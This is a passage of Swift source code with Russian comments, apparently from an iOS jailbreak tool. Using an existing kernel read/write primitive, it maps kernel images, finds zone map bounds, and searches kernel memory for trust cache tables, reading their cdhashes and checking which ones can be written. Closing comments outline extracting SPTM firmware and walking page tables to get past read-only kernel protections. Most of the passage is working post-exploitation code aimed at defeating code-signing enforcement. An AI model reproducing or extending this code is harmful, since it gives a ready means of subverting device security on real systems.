        if let cached = cachedImageIndex, cached.kernelBase == base, cached.slide == slide {
            return cached.images
        }
        var ignored: [String] = []
        let images = KernelImage.filesetImages(kernelBase: base, slide: slide,
                                               details: &ignored, includeAll: true) ?? []
        cachedImageIndex = (base, slide, images)
        details.append("образов ядра для проверки прав записи: \(images.count)")
        return images
    }

    /// Объединённые рантайм-диапазоны сегментов всех загруженных образов fileset.
    /// Эти адреса не принадлежат zone map, поэтому copy_validate не вызывает для
    /// них zone_element_bounds_check, а сами страницы отображены.
    private static func safeImageRanges() -> [Range<UInt64>] {
        let base = RPJKrwKernelBase()
        let slide = RPJKrwKernelSlide()
        guard base != 0 else { return [] }
        imageIndexLock.lock()
        if let cached = cachedSafeRanges, cached.kernelBase == base, cached.slide == slide {
            let ranges = cached.ranges
            imageIndexLock.unlock()
            return ranges
        }
        imageIndexLock.unlock()

        var ignored: [String] = []
        let images = allKernelImages(details: &ignored)
        var ranges: [Range<UInt64>] = []
        for image in images {
            for segment in image.segments where segment.vmsize > 0 {
                if let range = image.runtimeRange(of: segment) {
                    ranges.append(range)
                }
            }
        }
        ranges.sort { $0.lowerBound < $1.lowerBound }
        var merged: [Range<UInt64>] = []
        for range in ranges {
            if let last = merged.last, range.lowerBound <= last.upperBound {
                if range.upperBound > last.upperBound {
                    merged[merged.count - 1] = last.lowerBound..<range.upperBound
                }
            } else {
                merged.append(range)
            }
        }
        imageIndexLock.lock()
        cachedSafeRanges = (base, slide, merged)
        imageIndexLock.unlock()
        return merged
    }

    /// Адрес и длина целиком лежат в одном сегменте загруженного образа ядра.
    private static func liesInsideImageRange(_ address: UInt64, length: Int) -> Bool {
        guard address != 0, length > 0 else { return false }
        let end = address &+ UInt64(length)
        guard end > address else { return false }
        for range in safeImageRanges()
        where address >= range.lowerBound && end <= range.upperBound {
            return true
        }
        return false
    }

    /// Безопасно ли читать length байт по адресу через socket carrier Terminus.
    /// Вне образов ядра адрес может лежать в zone map, где copyout вызывает
    /// zone_element_bounds_check; чтение из защитной или невыделенной страницы
    /// (нулевые метаданные, zm_index = 0) валит ядро. Поэтому вне образов
    /// допускаем только адреса, похожие на начало объекта зоны: выравнивание 8,
    /// не граница 16-КиБ страницы, чтение не пересекает границу страницы.
    private static func isPlausibleZoneObjectAddress(_ address: UInt64, length: Int) -> Bool {
        guard address != 0, length > 0, address & 7 == 0 else { return false }
        let offset = address & (kernelPageSize - 1)
        guard offset != 0 else { return false }
        return offset + UInt64(length) <= kernelPageSize
    }

    private static func isSafeKernelRead(_ address: UInt64, length: Int) -> Bool {
        if liesInsideImageRange(address, length: length) { return true }
        return isPlausibleZoneObjectAddress(address, length: length)
    }

    /// Находит zone_info (XNU zalloc.c) в данных образа ядра: пару
    /// zi_map_range (вся zone map, ZONE_MAP_VA_SIZE = 24 ГиБ) и следующую за ней
    /// zi_ro_range (RO-подкарта). Сканируются только сегменты данных главного
    /// образа ядра, то есть адреса вне zone map.
    static func zoneMapRanges(details: inout [String]) -> ZoneMapRanges? {
        let base = RPJKrwKernelBase()
        let slide = RPJKrwKernelSlide()
        guard base != 0 else { return nil }
        imageIndexLock.lock()
        if let cached = cachedZoneRanges, cached.kernelBase == base, cached.slide == slide {
            let ranges = cached.ranges
            imageIndexLock.unlock()
            return ranges
        }
        imageIndexLock.unlock()

        var found: ZoneMapRanges?
        let images = allKernelImages(details: &details)
        if let kernel = images.first(where: { $0.identifier == "com.apple.kernel" }) ?? images.first {
            let wanted: Set<String> = ["__DATA_CONST", "__DATA", "__DATA_DIRTY", "__TEXT_CONST"]
            let chunkSize: UInt64 = 512 * 1024
            for segment in kernel.segments where wanted.contains(segment.name) {
                let scanBytes = min(segment.vmsize, 4 * 1024 * 1024)
                guard scanBytes >= 48, let range = kernel.runtimeRange(of: segment) else { continue }
                var scanned: UInt64 = 0
                while scanned + 48 <= scanBytes {
                    let size = Int(min(chunkSize, scanBytes - scanned))
                    guard size >= 48, let chunk = readBytes(range.lowerBound + scanned, size) else { break }
                    if let result = findZoneRanges(in: chunk) {
                        found = result
                        break
                    }
                    scanned += UInt64(max(8, size - 48))
                }
                if found != nil { break }
            }
        }
        if let found = found {
            details.append(String(format: "zone map: 0x%llx–0x%llx, RO-зона: 0x%llx–0x%llx",
                                  found.map.lowerBound, found.map.upperBound,
                                  found.readOnly.lowerBound, found.readOnly.upperBound))
        }
        imageIndexLock.lock()
        cachedZoneRanges = (base, slide, found)
        imageIndexLock.unlock()
        return found
    }

    /// Запоминает найденные диапазоны zone map из уже прочитанного куска данных
    /// образа ядра (вызывается при сканировании данных trust cache — бесплатно).
    private static func noteZoneRanges(in chunk: Data) {
        let base = RPJKrwKernelBase()
        let slide = RPJKrwKernelSlide()
        guard base != 0 else { return }
        imageIndexLock.lock()
        let known = cachedZoneRanges != nil && cachedZoneRanges!.kernelBase == base &&
            cachedZoneRanges!.slide == slide
        imageIndexLock.unlock()
        if known { return }
        guard let found = findZoneRanges(in: chunk) else { return }
        imageIndexLock.lock()
        cachedZoneRanges = (base, slide, found)
        imageIndexLock.unlock()
    }

    private static func findZoneRanges(in chunk: Data) -> ZoneMapRanges? {
        let count = chunk.count
        guard count >= 48 else { return nil }
        let mapSizes: Set<UInt64> = [UInt64(24) << 30, UInt64(32) << 30,
                                     UInt64(16) << 30, UInt64(8) << 30]
        let pageMask = kernelPageSize - 1
        return chunk.withUnsafeBytes { raw -> ZoneMapRanges? in
            var offset = 0
            while offset + 48 <= count {
                let mapMin = raw.loadUnaligned(fromByteOffset: offset, as: UInt64.self).littleEndian
                let mapMax = raw.loadUnaligned(fromByteOffset: offset + 8, as: UInt64.self).littleEndian
                let roMin = raw.loadUnaligned(fromByteOffset: offset + 16, as: UInt64.self).littleEndian
                let roMax = raw.loadUnaligned(fromByteOffset: offset + 24, as: UInt64.self).littleEndian
                let metaMin = raw.loadUnaligned(fromByteOffset: offset + 32, as: UInt64.self).littleEndian
                let metaMax = raw.loadUnaligned(fromByteOffset: offset + 40, as: UInt64.self).littleEndian
                if mapMin != 0, mapMax > mapMin, (mapMin & pageMask) == 0,
                   mapSizes.contains(mapMax - mapMin),
                   roMin > mapMin, roMax > roMin, roMax <= mapMax,
                   (roMin & pageMask) == 0, (roMax & pageMask) == 0,
                   roMax - roMin >= (mapMax - mapMin) / 50,
                   roMax - roMin <= (mapMax - mapMin) / 5,
                   metaMin != 0, metaMax > metaMin, (metaMin & pageMask) == 0,
                   metaMax - metaMin < (mapMax - mapMin) {
                    return ZoneMapRanges(map: mapMin..<mapMax, readOnly: roMin..<roMax)
                }
                offset += 8
            }
            return nil
        }
    }

    /// Возвращает описание read-only диапазона, если адрес лежит в сегменте
    /// образа ядра, отображённом только для чтения (__TEXT/__TEXT_EXEC/
    /// __DATA_CONST и т.п.), либо в RO-подкарте zone map (proc_ro, ucred).
    /// nil означает: адрес в writable-сегменте или обычной зоне кучи.
    static func readOnlySegmentDescription(address: UInt64, length: Int,
                                           includeZoneReadOnly: Bool = true) -> String? {
        guard address != 0, length > 0 else { return nil }
        var details: [String] = []
        let images = allKernelImages(details: &details)
        if !images.isEmpty {
            return readOnlySegmentDescription(address: address, length: length, images: images,
                                              includeZoneReadOnly: includeZoneReadOnly)
        }
        if includeZoneReadOnly, let zone = zoneMapRanges(details: &details)?.readOnly {
            let end = address &+ UInt64(length)
            if end > address, address < zone.upperBound, end > zone.lowerBound {
                return String(format: "zone map RO 0x%llx–0x%llx", zone.lowerBound, zone.upperBound)
            }
        }
        return nil
    }

    private static func readOnlySegmentDescription(address: UInt64, length: Int,
                                                   images: [KernelImage],
                                                   includeZoneReadOnly: Bool = true) -> String? {
        guard address != 0, length > 0 else { return nil }
        for image in images {
            if let segment = image.readOnlySegment(overlapping: address, length: length) {
                return "\(image.identifier):\(segment)"
            }
        }
        if includeZoneReadOnly, !images.isEmpty {
            var ignored: [String] = []
            if let zone = zoneMapRanges(details: &ignored)?.readOnly {
                let end = address &+ UInt64(length)
                if end > address, address < zone.upperBound, end > zone.lowerBound {
                    return String(format: "zone map RO 0x%llx–0x%llx", zone.lowerBound, zone.upperBound)
                }
            }
        }
        return nil
    }

    /// Правило read-only для сегмента образа ядра: __TEXT/__TEXT_EXEC/__TEXT_CONST,
    /// constified __DATA_CONST/__PRELINK_INFO/__LINKINFO либо отсутствие VM_PROT_WRITE.
    static func isReadOnlySegment(name: String, initprot: UInt32) -> Bool {
        if name == "__TEXT" || name == "__TEXT_EXEC" || name == "__TEXT_CONST" { return true }
        if name == "__DATA_CONST" || name == "__PRELINK_INFO" || name == "__LINKINFO" { return true }
        return (initprot & 0x2) == 0
    }

    private static func hexAddress(_ value: UInt64) -> String {
        return String(format: "0x%llx", value)
    }

    // MARK: Снимок для экрана диагностики read-only

    struct ReadOnlySegmentInfo {
        let image: String
        let name: String
        let start: UInt64
        let size: UInt64
    }

    struct ReadOnlyCandidateInfo {
        let address: UInt64
        let source: String
        let readOnlyReason: String?
    }

    struct ReadOnlyReport {
        let kernelReady: Bool
        let imagesCount: Int
        let zoneMap: Range<UInt64>?
        let zoneReadOnly: Range<UInt64>?
        let readOnlySegments: [ReadOnlySegmentInfo]
        let candidates: [ReadOnlyCandidateInfo]
        let error: String?
    }

    /// Снимок для экрана «Read-only»: какие сегменты образов ядра отображены
    /// только для чтения, какие кандидаты trust cache доступны для записи и
    /// границы RO-подкарты zone map (если их удалось найти в данных ядра).
    static func readOnlyDiagnostics() -> ReadOnlyReport {
        guard RPJKrwIsReady() else {
            return ReadOnlyReport(kernelReady: false, imagesCount: 0,
                                  zoneMap: nil, zoneReadOnly: nil, readOnlySegments: [],
                                  candidates: [], error: "сессия Terminus (Kernel R/W) не активна")
        }
        var details: [String] = []
        let images = allKernelImages(details: &details)
        guard !images.isEmpty else {
            return ReadOnlyReport(kernelReady: true, imagesCount: 0,
                                  zoneMap: nil, zoneReadOnly: nil, readOnlySegments: [],
                                  candidates: [], error: "карта образов ядра недоступна")
        }
        var segments: [ReadOnlySegmentInfo] = []
        for image in images {
            for item in image.readOnlySegments() {
                segments.append(ReadOnlySegmentInfo(image: image.identifier, name: item.name,
                                                    start: item.start, size: item.size))
            }
        }
        segments.sort { $0.start < $1.start }
        // Сначала поиск trust cache: он читает сегменты данных и попутно может
        // найти zone_info, чтобы не сканировать ядро повторно.
        let candidates = discoverTrustCaches(details: &details, limit: 8).map { candidate in
            ReadOnlyCandidateInfo(address: candidate.header.address,
                                  source: candidate.source,
                                  readOnlyReason: readOnlySegmentDescription(
                                      address: candidate.header.address,
                                      length: headerSize, images: images))
        }
        let zones = zoneMapRanges(details: &details)
        return ReadOnlyReport(kernelReady: true, imagesCount: images.count,
                              zoneMap: zones?.map, zoneReadOnly: zones?.readOnly,
                              readOnlySegments: segments, candidates: candidates, error: nil)
    }

    private static func resolveCandidate(address: UInt64, slide: UInt64) -> Header? {
        let runtime = address &+ slide
        if let header = validateHeader(at: runtime) { return header }
        if liesInsideImageRange(address, length: headerSize),
           let header = validateHeader(at: address) { return header }
        if let raw = readU64Safe(runtime), isKernelPointer(raw),
           let header = validateHeader(at: raw) { return header }
        if liesInsideImageRange(address, length: 8),
           let raw = readU64Safe(address), isKernelPointer(raw),
           let header = validateHeader(at: raw) { return header }
        return nil
    }

    private static func readU64Safe(_ address: UInt64) -> UInt64? {
        guard isSafeKernelRead(address, length: 8) else { return nil }
        return readU64(address)
    }

    private static func validateHeader(at address: UInt64) -> Header? {
        guard address != 0, isKernelPointer(address) else { return nil }
        // Чтение только по безопасному адресу: внутри образа ядра либо в
        // правдоподобном начале объекта зоны (выравнивание 8, не граница
        // страницы, чтение не пересекает границу 16-КиБ страницы). Значения в
        // данных ядра вроде границ zone map иначе валят ядро в copy_validate →
        // zone_element_bounds_check.
        guard isSafeKernelRead(address, length: headerSize) else { return nil }
        guard let data = readBytes(address, headerSize) else { return nil }
        guard let version = le32(data, 0), let count = le32(data, 4) else { return nil }
        guard version == 1 else { return nil }
        guard count >= 1, count <= 500_000 else { return nil }
        let uuid = [UInt8](data.subdata(in: 8..<24))
        guard uuid.contains(where: { $0 != 0 }) else { return nil }
        guard !uuid.allSatisfy({ $0 == 0xFF }) else { return nil }
        let total = UInt64(headerSize) + UInt64(count) * UInt64(entrySize)
        guard total <= 16 * 1024 * 1024 else { return nil }
        // Заголовок внутри образа ядра: вся таблица должна лежать в сегментах
        // образа, иначе чтение записей уйдёт в незамапленную память и уронит ядро.
        if liesInsideImageRange(address, length: headerSize) {
            guard liesInsideImageRange(address, length: Int(total)) else { return nil }
        }
        // Выборочная проверка записей: cdhash не нулевой, flags правдоподобны.
        // Читаем только те записи, чьё чтение безопасно: внутри образа ядра
        // или в той же странице, что и заголовок (не пересекая её границу).
        let headerPage = address & ~(kernelPageSize - 1)
        let sampleIndices: [UInt32] = count > 2 ? [0, count / 2, count - 1] : [0]
        for index in sampleIndices {
            let entryAddr = address + UInt64(headerSize) + UInt64(index) * UInt64(entrySize)
            let samePage = (entryAddr & ~(kernelPageSize - 1)) == headerPage
            let sampleSafe = liesInsideImageRange(entryAddr, length: entrySize) ||
                (samePage && isPlausibleZoneObjectAddress(entryAddr, length: entrySize))
            guard sampleSafe else { continue }
            guard let entry = readBytes(entryAddr, entrySize) else { return nil }
            let cdhash = [UInt8](entry.prefix(cdhashLength))
            guard cdhash.contains(where: { $0 != 0 }), !cdhash.allSatisfy({ $0 == 0xFF }) else { return nil }
            guard let flags = le32(entry, 20), flags <= 0x00FFFFFF else { return nil }
        }
        return Header(address: address, version: version, numEntries: count, entrySize: entrySize)
    }

    private static func readExistingCdhashes(_ header: Header, details: inout [String]) -> Set<Data>? {
        guard let count = Int(exactly: header.numEntries), count > 0 else { return nil }
        let tableStart = header.address + UInt64(headerSize)
        var result = Set<Data>()
        let chunkEntries = 512
        var index = 0
        while index < count {
            let batch = min(chunkEntries, count - index)
            let address = tableStart + UInt64(index * header.entrySize)
            guard let chunk = readBytes(address, batch * header.entrySize) else { return nil }
            for entryIndex in 0..<batch {
                let start = entryIndex * header.entrySize
                result.insert(chunk.subdata(in: start..<(start + cdhashLength)))
            }
            index += batch
        }
        details.append("trust cache: прочитано записей \(count)")
        return result
    }

    // MARK: Kernel memory helpers

    private static func readBytes(_ address: UInt64, _ size: Int) -> Data? {
        guard address != 0, size > 0, size <= 4 * 1024 * 1024 else { return nil }
        var data = Data(count: size)
        let status: Int32 = data.withUnsafeMutableBytes { raw in
            guard let base = raw.bindMemory(to: UInt8.self).baseAddress else { return -1 }
            return RPJKrwKread(address, base, size)
        }
        return status == RPJKrwStatusOKValue() ? data : nil
    }

    private static func writeBytes(_ address: UInt64, _ data: Data) -> Bool {
        guard address != 0, !data.isEmpty else { return false }
        let status: Int32 = data.withUnsafeBytes { raw in
            guard let base = raw.bindMemory(to: UInt8.self).baseAddress else { return -1 }
            return RPJKrwKwrite(address, base, data.count)
        }
        return status == RPJKrwStatusOKValue()
    }

    private static func readU32(_ address: UInt64) -> UInt32? {
        guard let data = readBytes(address, 4) else { return nil }
        return le32(data, 0)
    }

    private static func readU64(_ address: UInt64) -> UInt64? {
        guard let data = readBytes(address, 8) else { return nil }
        return le64(data, 0)
    }

    private static func le32(_ data: Data, _ offset: Int) -> UInt32? {
        guard offset >= 0, offset + 4 <= data.count else { return nil }
        return data.withUnsafeBytes { raw -> UInt32 in
            raw.loadUnaligned(fromByteOffset: offset, as: UInt32.self).littleEndian
        }
    }

    private static func le64(_ data: Data, _ offset: Int) -> UInt64? {
        guard offset >= 0, offset + 8 <= data.count else { return nil }
        return data.withUnsafeBytes { raw -> UInt64 in
            raw.loadUnaligned(fromByteOffset: offset, as: UInt64.self).littleEndian
        }
    }

    private static func hexString(_ data: Data) -> String {
        return data.map { String(format: "%02x", $0) }.joined()
    }

    private static func isKernelPointer(_ value: UInt64) -> Bool {
        let base = RPJKrwKernelBase()
        guard base != 0 else { return false }
        let bits: UInt32 = (base >> 40) == 0xffffff ? 39 : 42
        let mask = (UInt64(1) << bits) - 1
        var canonical = value & mask
        if canonical & (UInt64(1) << (bits - 1)) != 0 {
            canonical |= ~mask
        }
        if bits == 39 {
            return canonical >= 0xffffffdc00000000 && canonical <= 0xfffffffbffffffff
        }
        return canonical >= 0xfffffe0000000000 && canonical <= 0xfffffecfffffffff
    }

    // MARK: Образ Mach-O в памяти ядра (ядро или кекст из fileset)

    private struct KernelImage {
        let identifier: String
        let runtimeBase: UInt64
        let slide: UInt64
        let textVMAddr: UInt64
        let segments: [Segment]
        let symtab: SymbolTable?
        let filesetEntries: [FilesetEntry]

        static func filesetImages(kernelBase: UInt64, slide: UInt64,
                                  details: inout [String],
                                  includeAll: Bool = false) -> [KernelImage]? {
            guard let main = KernelImage(identifier: "com.apple.kernel", runtimeBase: kernelBase,
                                         slide: slide) else {
                details.append("заголовок Mach-O ядра не прочитан")
                return nil
            }
            var images: [KernelImage] = [main]
            for entry in main.filesetEntries {
                let id = entry.id.lowercased()
                if !includeAll {
                    let interesting = id.contains("amfi") || id.contains("mobilefileintegrity") ||
                        id.contains("trust") || id.contains("kernel")
                    guard interesting else { continue }
                }
                let runtime = entry.vmaddr &+ slide
                if let image = KernelImage(identifier: entry.id, runtimeBase: runtime, slide: slide) {
                    images.append(image)
                }
                if images.count >= 512 { break }
            }
            if includeAll {
                details.append("образов fileset: \(images.count)")
            } else {
                details.append("образы ядра: \(images.map { $0.identifier }.joined(separator: ", "))")
            }
            return images
        }

        init?(identifier: String, runtimeBase: UInt64, slide: UInt64) {
            guard let header = KernelTrustCache.readBytes(runtimeBase, 32),
                  let magic = KernelTrustCache.le32(header, 0),
                  magic == 0xFEEDFACF,
                  let ncmds = KernelTrustCache.le32(header, 16),
                  let sizeofcmds = KernelTrustCache.le32(header, 20),
                  ncmds > 0, ncmds < 8192, sizeofcmds >= 8, sizeofcmds <= 0x80000 else {
                return nil
            }
            guard let commands = KernelTrustCache.readBytes(runtimeBase + 32, Int(sizeofcmds)) else {
                return nil
            }
            var segments: [Segment] = []
            var symtab: SymbolTable?
            var filesets: [FilesetEntry] = []
            var offset = 0
            for _ in 0..<ncmds {
                guard offset + 8 <= commands.count,
                      let cmd = KernelTrustCache.le32(commands, offset),
                      let cmdsize = KernelTrustCache.le32(commands, offset + 4),
                      cmdsize >= 8, offset + Int(cmdsize) <= commands.count else { break }
                let size = Int(cmdsize)
                if cmd == 0x19, size >= 72 { // LC_SEGMENT_64
                    let nameData = commands.subdata(in: offset + 8..<offset + 24)
                    var name = String(data: nameData, encoding: .ascii) ?? ""
                    name = name.trimmingCharacters(in: CharacterSet(charactersIn: "\0"))
                    let vmaddr = KernelTrustCache.le64(commands, offset + 24) ?? 0
                    let vmsize = KernelTrustCache.le64(commands, offset + 32) ?? 0
                    let fileoff = KernelTrustCache.le64(commands, offset + 40) ?? 0
                    let filesize = KernelTrustCache.le64(commands, offset + 48) ?? 0
                    let maxprot = KernelTrustCache.le32(commands, offset + 56) ?? 0
                    let initprot = KernelTrustCache.le32(commands, offset + 60) ?? 0
                    segments.append(Segment(name: name, vmaddr: vmaddr, vmsize: vmsize,
                                            fileoff: fileoff, filesize: filesize,
                                            initprot: initprot, maxprot: maxprot))
                } else if cmd == 0x2, size >= 24 { // LC_SYMTAB
                    let symoff = KernelTrustCache.le32(commands, offset + 8) ?? 0
                    let nsyms = KernelTrustCache.le32(commands, offset + 12) ?? 0
                    let stroff = KernelTrustCache.le32(commands, offset + 16) ?? 0
                    let strsize = KernelTrustCache.le32(commands, offset + 20) ?? 0
                    symtab = SymbolTable(symoff: symoff, nsyms: nsyms, stroff: stroff, strsize: strsize)
                } else if cmd == 0x80000035, size >= 32 { // LC_FILESET_ENTRY
                    let vmaddr = KernelTrustCache.le64(commands, offset + 8) ?? 0
                    let entryId = KernelTrustCache.le32(commands, offset + 24) ?? 0
                    let stringStart = offset + Int(entryId)
                    if entryId < UInt32(size), stringStart < offset + size {
                        var bytes: [UInt8] = []
                        var cursor = stringStart
                        while cursor < offset + size, bytes.count < 128 {
                            let byte = commands[cursor]
                            if byte == 0 { break }
                            bytes.append(byte)
                            cursor += 1
                        }
                        let id = String(decoding: bytes, as: UTF8.self)
                        filesets.append(FilesetEntry(vmaddr: vmaddr, id: id))
                    }
                }
                offset += size
            }
            guard let text = segments.first(where: { $0.name == "__TEXT" }) ?? segments.first else {
                return nil
            }
            self.identifier = identifier
            self.runtimeBase = runtimeBase
            self.slide = slide
            self.textVMAddr = text.vmaddr
            self.segments = segments
            self.symtab = symtab
            self.filesetEntries = filesets
        }

        func runtimeAddress(forFileOffset fileOffset: UInt64) -> UInt64? {
            for segment in segments where segment.filesize > 0 {
                if fileOffset >= segment.fileoff, fileOffset < segment.fileoff + segment.filesize {
                    let runtimeSegment = runtimeBase &+ (segment.vmaddr &- textVMAddr)
                    return runtimeSegment &+ (fileOffset &- segment.fileoff)
                }
            }
            return nil
        }

        /// Диапазон сегмента в рантайм-адресах ядра (с учётом KASLR slide).
        func runtimeRange(of segment: Segment) -> Range<UInt64>? {
            guard segment.vmsize > 0 else { return nil }
            let start = runtimeBase &+ (segment.vmaddr &- textVMAddr)
            let end = start &+ segment.vmsize
            guard end > start else { return nil }
            return start..<end
        }

        /// Сегмент отображён только для чтения: __TEXT/__TEXT_EXEC и constified
        /// __DATA_CONST (после boot Apple переводит его в read-only), либо у
        /// сегмента нет права VM_PROT_WRITE в initprot.
        func isReadOnly(_ segment: Segment) -> Bool {
            return KernelTrustCache.isReadOnlySegment(name: segment.name, initprot: segment.initprot)
        }

        /// Имя read-only сегмента, если [address, address+length) пересекает его.
        func readOnlySegment(overlapping address: UInt64, length: Int) -> String? {
            guard length > 0 else { return nil }
            let end = address &+ UInt64(length)
            guard end > address else { return nil }
            for segment in segments where isReadOnly(segment) {
                guard let range = runtimeRange(of: segment) else { continue }
                if address < range.upperBound, end > range.lowerBound {
                    return segment.name
                }
            }
            return nil
        }

        /// Read-only сегменты образа с их рантайм-диапазонами.
        func readOnlySegments() -> [(name: String, start: UInt64, size: UInt64)] {
            var result: [(name: String, start: UInt64, size: UInt64)] = []
            for segment in segments where isReadOnly(segment) {
                guard let range = runtimeRange(of: segment) else { continue }
                result.append((segment.name, range.lowerBound, range.upperBound - range.lowerBound))
            }
            return result
        }

        func trustCacheSymbolCandidates(details: inout [String]) -> [(name: String, address: UInt64)] {
            guard let symtab = symtab, symtab.nsyms > 0, symtab.nsyms <= 2_000_000,
                  symtab.strsize > 0, symtab.strsize <= 64 * 1024 * 1024 else {
                details.append("\(identifier): таблица символов недоступна")
                return []
            }
            // 1. Строковая таблица: собираем смещения имён с trust и cache.
            var nameOffsets: [UInt32: String] = [:]
            let chunkSize: UInt32 = 262_144
            var carry = Data()
            var carryStart: UInt32 = 0
            var consumed: UInt32 = 0
            let scanLimit = min(symtab.strsize, 8 * 1024 * 1024)
            while consumed < scanLimit, nameOffsets.count <= 512, !KernelTrustCache.scanExpired() {
                let size = min(chunkSize, scanLimit - consumed)
                guard let address = runtimeAddress(forFileOffset: UInt64(symtab.stroff + consumed)),
                      let chunk = KernelTrustCache.readBytes(address, Int(size)) else { break }
                let combined = carry + chunk
                let bytes = [UInt8](combined)
                var nameStart = 0
                var cursor = 0
                while cursor < bytes.count {
                    if bytes[cursor] == 0 {
                        if cursor > nameStart, cursor - nameStart <= 128 {
                            let name = String(decoding: bytes[nameStart..<cursor], as: UTF8.self)
                            let lower = name.lowercased()
                            if lower.contains("trust"), lower.contains("cache"),
                               !name.isEmpty, nameOffsets.count <= 512 {
                                nameOffsets[carryStart + UInt32(nameStart)] = name
                            }
                        }
                        nameStart = cursor + 1
                    }
                    cursor += 1
                }
                if nameStart < bytes.count {
                    carry = Data(bytes[nameStart..<bytes.count])
                    carryStart = carryStart + UInt32(nameStart)
                } else {
                    carry = Data()
                    carryStart = carryStart + UInt32(bytes.count)
                }
                consumed += size
            }
            guard !nameOffsets.isEmpty else { return [] }
            // 2. Таблица nlist_64: сопоставляем strx и n_value.
            var result: [(name: String, address: UInt64)] = []
            let entriesPerChunk = 2048
            var symbolIndex: UInt32 = 0
            while symbolIndex < symtab.nsyms, result.count <= 64, !KernelTrustCache.scanExpired() {
                let batch = min(UInt32(entriesPerChunk), symtab.nsyms - symbolIndex)
                let offset = UInt64(symtab.symoff) + UInt64(symbolIndex) * 16
                guard let address = runtimeAddress(forFileOffset: offset),
                      let chunk = KernelTrustCache.readBytes(address, Int(batch) * 16) else { break }
                for index in 0..<Int(batch) {
                    let base = index * 16
                    guard let strx = KernelTrustCache.le32(chunk, base),
                          let name = nameOffsets[strx],
                          let value = KernelTrustCache.le64(chunk, base + 8), value != 0 else { continue }
                    result.append((name, value))
                }
                symbolIndex += batch
            }
            // Предпочитаем имена со словом list (указатель на список/таблицу).
            result.sort { lhs, rhs in
                let l = lhs.name.lowercased().contains("list")
                let r = rhs.name.lowercased().contains("list")
                if l != r { return l }
                return lhs.name < rhs.name
            }
            details.append("\(identifier): символов-кандидатов trust cache: \(result.count)")
            return result
        }

        func scanDataSegmentPointers(details: inout [String]) -> [Header] {
            var headers: [Header] = []
            var seen = Set<UInt64>()
            let wanted: Set<String> = ["__DATA_CONST", "__DATA", "__DATA_DIRTY"]
            for segment in segments where wanted.contains(segment.name) {
                let scanBytes = min(segment.vmsize, 4 * 1024 * 1024)
                guard scanBytes >= 8 else { continue }
                let runtimeSegment = runtimeBase &+ (segment.vmaddr &- textVMAddr)
                var candidatePointers = Set<UInt64>()
                let chunkSize = 512 * 1024
                var scanned: UInt64 = 0
                while scanned < scanBytes, candidatePointers.count <= 1024,
                      !KernelTrustCache.scanExpired() {
                    let size = Int(min(UInt64(chunkSize), scanBytes - scanned))
                    guard let chunk = KernelTrustCache.readBytes(runtimeSegment + scanned, size) else { break }
                    KernelTrustCache.noteZoneRanges(in: chunk)
                    let words = size / 8
                    for word in 0..<words {
                        guard let raw = KernelTrustCache.le64(chunk, word * 8) else { continue }
                        if KernelTrustCache.isKernelPointer(raw) {
                            candidatePointers.insert(raw)
                            if candidatePointers.count > 1024 { break }
                        }
                    }
                    scanned += UInt64(size)
                }
                // Сначала кандидаты внутри образов ядра (чтение по ним безопасно
                // всегда), затем адреса в куче, прошедшие фильтр безопасного
                // чтения. Значения-границы zone map (page-aligned) пропускаются:
                // чтение из защитной страницы валит ядро.
                let ordered = candidatePointers.sorted { lhs, rhs in
                    let l = KernelTrustCache.liesInsideImageRange(lhs, length: KernelTrustCache.headerSize)
                    let r = KernelTrustCache.liesInsideImageRange(rhs, length: KernelTrustCache.headerSize)
                    if l != r { return l }
                    return lhs < rhs
                }
                var skipped = 0
                for pointer in ordered.prefix(1024) {
                    guard KernelTrustCache.isSafeKernelRead(pointer, length: KernelTrustCache.headerSize) else {
                        skipped += 1
                        continue
                    }
                    if let header = KernelTrustCache.validateHeader(at: pointer),
                       seen.insert(header.address).inserted {
                        details.append("\(identifier): указатель на trust cache в сегменте \(segment.name)")
                        headers.append(header)
                        if headers.count >= 16 { return headers }
                    }
                }
                if skipped > 0 {
                    details.append("\(identifier): пропущено небезопасных указателей: \(skipped)")
                }
            }
            return headers
        }
    }
}

// MARK: - Process state

/// Наблюдение за процессом (состояние после запуска Sileo).
enum ProcessInspector {
    /// Ищет запущенный процесс по имени p_comm через sysctl KERN_PROC_ALL.
    static func runningProcess(named name: String) -> pid_t? {
        var mib: [Int32] = [CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0]
        var size = 0
        guard sysctl(&mib, 4, nil, &size, nil, 0) == 0, size > 0 else { return nil }
        var buffer = [UInt8](repeating: 0, count: size)
        guard sysctl(&mib, 4, &buffer, &size, nil, 0) == 0, size > 0 else { return nil }
        let stride = MemoryLayout<kinfo_proc>.stride
        guard stride > 0 else { return nil }
        let count = size / stride
        for index in 0..<count {
            let pid = buffer.withUnsafeBytes { raw -> pid_t in
                let info = raw.loadUnaligned(fromByteOffset: index * stride, as: kinfo_proc.self)
                return info.kp_proc.p_pid
            }
            guard pid > 0 else { continue }
            let comm = buffer.withUnsafeBytes { raw -> String in
                let info = raw.loadUnaligned(fromByteOffset: index * stride, as: kinfo_proc.self)
                var tuple = info.kp_proc.p_comm
                let bytes = withUnsafeBytes(of: &tuple) { rawTuple -> [UInt8] in
                    return Array(rawTuple.prefix(while: { $0 != 0 }))
                }
                return String(decoding: bytes, as: UTF8.self)
            }
            if comm == name {
                return pid
            }
        }
        return nil
    }
}



// MARK: - SPTM (iOS 27, arm64e: iPhone и iPad)

/// Модуль SPTM: извлечение прошивки SPTM из памяти ядра и обход её
/// read-only защиты через таблицы страниц. Работает только через kernel R/W
/// Terminus (RPJKrwKread / RPJKrwKwrite) и не меняет интерфейс приложения.
///
/// SPTM (Secure Page Table Monitor) — монитор, который на iOS 27 управляет
/// таблицами страниц ядра (A13 и новее; и iPhone, и iPad). Сегменты образа
/// ядра (__TEXT, __TEXT_EXEC, constified __DATA_CONST) отображены только для
/// чтения, поэтому прямая запись Terminus в такую страницу даёт Data Abort.
///
/// Порядок работы повторяет открытый Relaxin (owngoal-dev/Relaxin, MIT):
///
/// 1. `extractRuntimeFirmware()` — по символу ядра `sptm_args` находит
///    отладочный заголовок SPTM/TXM, по нему живой адрес образа SPTM, читает
///    Mach-O SPTM целиком (заголовок, LC_SEGMENT_64, сегменты) и сохраняет
///    его в Documents/RecPlayLogs/sptm.runtime.release — это и есть «добыча»
///    SPTM с устройства.
/// 2. `translate(address:)` — по таблице `ptov_table` переводит физические
///    адреса таблиц страниц в виртуальные и проходит 4 уровня 16-КиБ таблиц
///    от корня ядра (`kernel_pmap`, при его отсутствии — `cpu_ttep`) до
///    leaf-PTE нужной страницы, показывая PTE, его права и признак read-only.
